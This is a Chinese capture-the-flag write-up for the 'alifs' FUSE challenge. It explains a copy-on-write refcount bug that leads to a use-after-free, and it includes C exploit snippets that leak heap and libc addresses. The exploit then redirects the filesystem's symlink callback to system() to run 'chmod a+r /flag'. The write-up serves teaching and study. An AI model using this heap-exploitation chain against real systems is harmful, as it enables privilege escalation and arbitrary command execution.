# alifs

一道fuse题目, 给了一个用户态文件系统的实现, 其中实现的write操作存在COW(copy on write)漏洞, 当文件存在硬链接时, 如果写失败, 就会导致引用计数减一而实际堆块指针还在, 从而造成UAF。

## 题目背景

题目附件给了以下文件:

- `run.sh`/`run_qemu.sh`: 启动脚本, 用于启动QEMU虚拟机并挂载文件系统镜像。
- `bzImage`: Linux内核镜像。
- `rootfs.cpio.gz`: 根文件系统的cpio归档。
- `kctf-pow`: 工作量证明, 防止有人暴力破解或对服务器进行DoS攻击。在连接服务器后, 服务器会先给你一个哈希算术难题，需要计算出答案并把结果发回给服务器，服务器验证通过后才会进入真正的环境。这个计算过程通常需要耗费一定的CPU时间，一般通过题目给的程序计算。

真正的题目程序文件在`rootfs.cpio.gz`中, 需要通过`gzip rootfs.cpio.gz | cpio -idmv`命令解压后才能看到。解压后可以看到一个名为`alifs`的可执行文件, 以及一些相关的库文件和busybox命令。

除了`alifs`文件外, 题目还给了一个`init`脚本, 该脚本会在系统启动时运行, 负责挂载文件系统并启动一个shell。脚本内容如下:

```sh
#!/bin/sh
export PATH=/bin
mount -t proc none /proc
mount -t sysfs none /sys
mknod /dev/null c 1 3
mknod /dev/fuse c 10 229
# mknod /dev/console c 5 1
mknod /dev/vda b 253 0
chmod 600 /dev/*
chmod 666 /dev/null

exec 0</dev/console
exec 1>/dev/console
exec 2>/dev/console
echo -e "Boot took $(cut -d' ' -f1 /proc/uptime) seconds"

cat /dev/vda > /flag
rm /dev/vda

chown 666:0 /flag
chmod 400 /flag

chown 0:666 /dev/fuse
chmod 660 /dev/fuse

mkdir /work
chmod 755 /work
chown 1000:0 /work

mkdir /cow
chown 666:0 /cow

chown 0:666 /bin/fusermount /bin/fusermount3
chmod 4750 /bin/fusermount /bin/fusermount3

stty -echo
setuidgid 666 /alifs -o allow_other -s /cow </dev/null >/dev/null
setuidgid 1000 sh

umount /proc
umount /sys
poweroff -d 0 -f
```

可以看到, `init`脚本在创建flag文件及相关目录后, 会以用户ID 666的身份运行`alifs`文件。随后会以用户ID 1000的身份启动一个shell。这里因为fuse程序一般都会fork出一个子进程来处理文件系统请求, 然后父进程直接退出, 所以自然而然地就去执行下面的`shell`了。而当shell程序退出后, 系统才会执行`umount`和`poweroff`命令关闭系统。

## 漏洞分析

使用IDA打开`alifs`文件, 首先分析其中的`main`函数:

```c
__int64 __fastcall main(unsigned int a1, char **a2, char **a3)
{
  v13 = __readfsqword(0x28u);
  v11[0] = 16LL;
  v11[1] = "welcome to alifs";
  v3 = (_OWORD *)sub_1DF40(0x20uLL);
  *v3 = 0LL;
  v3[1] = 0LL;
  sub_16E6C(v3);
  v9 = v3;
  *(_QWORD *)v3 = 1LL;
  v4 = sub_17DDC(v11);
  v5 = sub_17DCA(v11);
  sub_17DF8((char *)v9 + 8, v5, v4);
  v6 = v9;
  v10 = &v8;
  sub_173A4(v12, "not_flag", &v8);
  *(_QWORD *)sub_17AD8(&unk_FA1A0, v12) = v6;
  sub_170D6(v12);
  return sub_156D9(a1, a2, &off_F3D00, 0LL);
}
```

`main`函数最后调用的`sub_156D9`即为文件系统注册回调函数, 其中传入了一个函数指针数组`off_F3D00`。这个数组定义在`.data.rel.ro`段中, 包含了文件系统的各种操作函数指针。根据fuse的fuse_operations结构体定义, 可以对应到各个文件系统操作:

```asm
.data.rel.ro:00000000000F3D00 fuse_op         dq offset Getattr       ; DATA XREF: main+F8↑o
.data.rel.ro:00000000000F3D08                 align 20h
.data.rel.ro:00000000000F3D20                 dq offset Unlink
.data.rel.ro:00000000000F3D28                 align 20h
.data.rel.ro:00000000000F3D40                 dq offset Link
.data.rel.ro:00000000000F3D48                 align 20h
.data.rel.ro:00000000000F3D60                 dq offset Open
.data.rel.ro:00000000000F3D68                 dq offset Read
.data.rel.ro:00000000000F3D70                 dq offset Write
...
.data.rel.ro:00000000000F3DC0                 dq offset Readdir
.data.rel.ro:00000000000F3DC8                 align 20h
.data.rel.ro:00000000000F3DE0                 dq offset Destroy
.data.rel.ro:00000000000F3DE8                 align 10h
.data.rel.ro:00000000000F3DF0                 dq offset Creat
```

重点关注其中的读写操作, 在`Write`函数中, 发现了如下代码片段:

```c
if ( file_node->ref_count == 1 )
{
    v5 = get_length(&file_node->file_buffer.data_begin);
    if ( v5 < v17 )
    sub_17572(&file_node->file_buffer.data_begin, v17);
    v6 = sub_1754E(&file_node->file_buffer);
    memcpy((void *)(v6 + offset), buffer, size);
    v4 = size;
}
else                                        // count > 1
{
    new_node = (Node *)Malloc(0x20uLL);
    *(_OWORD *)&new_node->ref_count = 0LL;
    *(_OWORD *)&new_node->file_buffer.data_end = 0LL;
    Init_struct((__int64)new_node);
    v19 = new_node;
    new_node->ref_count = 1LL;
    sub_17666((__int64 *)&v19->file_buffer, (__int64 *)&file_node->file_buffer);// copy data
    --file_node->ref_count;                   // sub reference
    file_node = v19;
    v8 = get_length(&v19->file_buffer.data_begin);
    if ( v8 < v17 )
    sub_17572(&file_node->file_buffer.data_begin, v17);// extend capacity
    v9 = sub_1754E(&file_node->file_buffer);
    memcpy((void *)(v9 + offset), buffer, size);
    v10 = file_node;
    *(_QWORD *)(Get_value(&map_pair) + 32) = v10;// update dir_map
    v4 = size;
}
```

这里注意到, 当文件的引用计数大于1时, 会执行COW逻辑, 先分配一个新的节点, 然后将原节点的数据拷贝过去, 接着将原节点的引用计数减一, 最后进行写(扩容)操作。问题就出在这里, 程序是先进行的引用计数减一操作, 而后才进行的尝试写, 如果容量不够就尝试扩容。但这里使用的是c++的`vector`(这里后面再说)自带的`resize`进行扩容, 如果扩容失败, 会直接抛出异常, 导致后面的写操作以及更改文件目录表的操作根本没有进行, 但引用计数已经被减一了。这时如果unlink掉另一个对该node引用的文件, 则该node块将会被直接释放掉, 但我们手里还保留着一个对该node块存在引用的文件, 从而造成UAF。

### 数据结构

之前提到, 题目中使用了c++的`vector`来存储文件数据, 这里简单分析一下相关的数据结构。

首先是文件节点结构体`Node`, 该结构体包含了文件的引用计数和文件数据缓冲区:

```c
struct Node
{
    unsigned long long ref_count;      // 引用计数
    vector<char> file_buffer;        // 文件数据缓冲区
};
```

也就是说, 每个文件节点都维护了一个`vector<char>`来存储文件的实际数据。

`vector`是一个c++模板类, 不论模板类型是什么, 其内部包含且仅包含三个指针: `data_start`指向数据的起始位置, `data_finish`指向数据的结束位置, `data_end_of_storage`指向分配的内存的结束位置, 而其实际的数据则存放在堆上额外申请的内存中:

```c
template<typename _Tp, typename _Alloc = std::allocator<_Tp> > 
class vector : protected _Vector_base<_Tp, _Alloc>

template<typename _Tp, typename _Alloc> 
struct _Vector_base { 
    typedef typename __gnu_cxx::__alloc_traits<_Alloc>::template rebind<_Tp>::other _Tp_alloc_type; 
    typedef typename __gnu_cxx::__alloc_traits<_Tp_alloc_type>::pointer pointer; 
    struct _Vector_impl_data { 
        pointer _M_start; 
        pointer _M_finish; 
        pointer _M_end_of_storage;
    };
};
```

因此, 在本题中, 每个文件对应的`Node`结构体的实际内存布局如下:

```c
typedef struct {
    unsigned long cnt;
    void* file_data_start;
    void* file_data_finish;
    void* file_data_end_of_storage;
} file_node;
```

也就是0x20个字节, 这与我们在`main`函数中看到的`Malloc(0x20uLL)`分配大小是一致的。

而文件的实际数据则存放在`file_data_start`指针指向的堆内存中。

此外, 题目中还维护了一个目录映射表`dir_map`, 用于将文件名映射到对应的`Node`结构体指针。该映射表使用了一个简单的哈希表实现(`map<string, Node*>`), 其中每个键值对包含文件名和对应的`Node`指针:

```c
__int64 __fastcall main(unsigned int a1, char **a2, char **a3)
{
  v13 = __readfsqword(0x28u);
  v11[0] = 16LL;
  v11[1] = "welcome to alifs";
  v3 = (struct Node *)Malloc(0x20uLL); 
  *(_OWORD *)&v3->ref_count = 0LL;
  *(_OWORD *)&v3->file_buffer.data_end = 0LL;
  Init_struct((__int64)v3);
  v9 = v3;
  v3->ref_count = 1LL;
  data_end_ptr = sub_17DDC(v11);
  data_begin_ptr = sub_17DCA(v11);
  Construct_data_struct(&v9->file_buffer, data_begin_ptr, data_end_ptr);
  v6 = v9;
  v10 = &v8;
  To_string_obj(string_obj, "not_flag", &v8);
  *(_QWORD *)Map_insert(&dir_map, string_obj) = v6;// map<string, node>
  Free_string_obj(string_obj);
  return Reg_fuse(a1, a2, &fuse_op, 0LL);
}
```

也正是在`write`函数中, 当`vector.resize`失败, 导致后续更新`dir_map`表的操作没有执行, 我们才能继续使用原来的文件名来访问已经被释放的`Node`结构体, 从而实现UAF利用。 

## 利用

首先需要有三个文件:

- `not_flag`: fuse程序给的初始文件, 创建了一个文件node。
- `linkfile`: 用于创建对第一个文件的硬链接, 引用同一个node。
- `newfile`: 用于申请被释放后的UAF堆块。

由于`not_flag`文件已经存在, 所以我们只需要先创建一个新的文件`newfile`, 这样就会分配一个新的node(避免后续抢占释放的UAF堆块)。随后我们对`not_flag`创建一个硬链接`linkfile`, 这样`not_flag`和`linkfile`就引用了同一个node, 引用计数变为2。

```c
// get the file node first
creat(newfile, 0666);
// add the reference count
link(targetfile, linkfile);
```

接着我们对`not_flag`进行写操作, 触发COW逻辑。这里我们使用`pwrite`来指定从一个非常大的偏移量的位置开始写, 以确保`vector.resize`扩容失败。此时, `not_flag`和`linkfile`在alifs文件系统的目录映射表中都保留着对同一个node的映射, 但该node的引用计数已经被减为1。

```c
int lnfd = open(linkfile, O_RDWR);
// copy on write failed happens here
pwrite(lnfd, "", 1, 0x10000000000000ull);
```

此时我们再删除`not_flag`, 这样node的引用变为0后就会自动释放掉该node块, 但该堆块仍在目录映射表中作为`linkfile`文件的控制node存在。

```c
// get a UAF trunk, as the linkfile's file_node(size: 0x20)
unlink(targetfile);
```

接着我们对`newfile`进行写操作, 写数据size为0x20, 由于最开始`newfile`的vector为空, 则会先申请一个大小为0x20的堆块, 这样就会正好分配到之前被释放掉的node堆块。**此时该UAF堆块及既作为`linkfile`文件的node控制堆块, 又作为`newfile`文件的vector数据堆块**。写入的数据需要是一个合适的node结构体数据, 我们选择对`linkfile`文件的控制结构进行初始化覆写:

```c
// alloc the trunk as newfile's data buffer(size: 0x20), and fill it with a feat controlled data
file_node fn = {1, 0, 0, 0};
int newfd = open(newfile, O_RDWR);
pwrite(newfd, fn, sizeof(file_node), 0);
close(newfd);
```

最后我们再对`linkfile`进行写操作, 由于`linkfile`的node结构体已经被我们覆写为一个引用计数为1且数据指针为空的node, 所以这次写操作会直接走正常写入逻辑, 并且由于数据指针为空, 会触发`vector.resize`进行扩容。此时vector会重新申请一个堆块来存储数据, 并将堆块的地址写入到node的vector数据指针中。

```c
// make alifs to fill the file_node's vector<char> members
pwrite(lnfd, "", 1, 0);
```

通过`newfile`文件将该堆块中的内容读取出来, 即可泄露出堆地址。这里注意一定要重新打开文件读取, 否则会因为内核文件页缓存(内核认为两次读写之间没有新写入其他数据而直接返回第一次写入的数据缓存)导致读取不到最新的数据。

```c
int newfd = open(newfile, O_RDONLY);
pread(newfd, fn, sizeof(file_node), 0);
close(newfd);
```

接着我们尝试泄露除libc地址。这里可以通过申请一个`unsorted bin`块再释放, 这样`unsorted bin`堆块中就会存放指向libc中arena地址的fd/bk指针。然后将该堆块的指针写入到`linkfile`的node中, 再通过`newfile`读取出来即可。

```c
// alloc an unsorted bin chunk
pwrite(lnfd, "", 1, 0x410);
leak(&fn);
// free the unsorted bin chunk
pwrite(lnfd, "", 1, 0x1000);
overwrite(&fn);
// leak libc address from the freed unsorted bin chunk
pread(lnfd, &fn, sizeof(fn), 0);
void* libc_addr = fn.file_data_start;
printf("leaked libc addr: 0x%llx\n", fn.file_data_start);
```

拿到libc地址后, 我们即可尝试将`fuse_op`表中的文件操作回调函数指针覆写为`system`函数地址, 然后通过对某个文件进行读写操作来执行`system("/bin/sh")`获取shell。

这里可以这么操作的原因在于, `fuse_op`表虽然是存放在`.data.rel.ro`段中的全局变量, 但在调用`fuse`注册函数时, 该表会被`libfuse`库复制一份到堆上, 并且后续的文件操作都是通过堆上的这份表来调用的, 所以我们只需要将堆上的表覆写掉即可。

此外, 另一个需要思考的问题在于覆写哪个函数指针, 由于我们最后要将一条命令作为第一个参数传递给`system`函数, 而大多数文件操作函数的第一个参数都是文件名, 且需要是/cow目录下的文件才会触发`alifs`的回调函数, 内核会对文件名参数进行解析并检查。

而对于`symlink`函数来说, 其第一个参数是目标文件, 第二个参数是链接文件名。而第一个参数仅是一个文本字符串, **内核并不会对其进行任何检查(包括是否合法、是否存在等)**, 只是单纯地将其写入的链接文件中。所以这里我们就可以选择将`symlink`函数指针覆写为`system`函数地址, 然后调用`symlink("chmod a+r /flag","/cow/x")`来执行命令获取flag。

```c
// overwrite the fuse_op "symlink" to system
int fuse_op_offset = 0x128f0;
int first_chunk_offset = 0x12350;
int main_arena_offset = 0x209f10;
int system_offset = 0x53b00;
void* fuse_op = first_chunk - first_chunk_offset + fuse_op_offset;
fn = (file_node){1, fuse_op, fuse_op+sizeof(file_node), fuse_op+sizeof(file_node)};
overwrite(&fn);
void* system = libc_addr - main_arena_offset + system_offset;
fn.cnt = (unsigned long)system;
int ret = pwrite(lnfd, &system, 8, 0);
close(lnfd);

symlink("chmod a+r /flag","/cow/x");
```

## 调试技巧

在本地调试过程中, 可以通过修改`run.sh`启动脚本中的内容改变qemu的启动参数(如-s打开内核调试)或将写好的exp编译后直接放入rootfs文件系统(需要重新归档压缩)中:

```sh
#!/bin/sh
cd ./rootfs
gcc -static -o exp exp.c
find . | cpio -H newc -o | gzip > ../rootfs.cpio.gz
cd ..
exec qemu-system-x86_64 \
    -m 128M \
    -kernel bzImage \
    -initrd rootfs.cpio.gz \
    -append 'rdinit=init console=ttyS0 oops=panic panic=1 quiet' \
    -monitor /dev/null \
    -cpu kvm64,+smep,+smap \
    -smp cores=1,threads=1 \
    -nographic \
    -drive file=/flag,if=virtio,format=raw,readonly
```

也可以通过修改`init`初始化脚本来提权调试, 比如以root身份运行shell来查看程序的运行内存分布:

```sh
setuidgid 0 sh
$ cat /proc/<alifs_pid>/maps
```

## 总结

本题通过对fuse文件系统的write操作实现中的COW漏洞进行利用, 成功实现了UAF利用并最终覆写函数指针实现任意命令执行。题目中涉及了c++的`vector`模板类的内存分析, 以及fuse文件系统的工作原理, 需要对这些内容有一定了解才能顺利分析和利用漏洞。
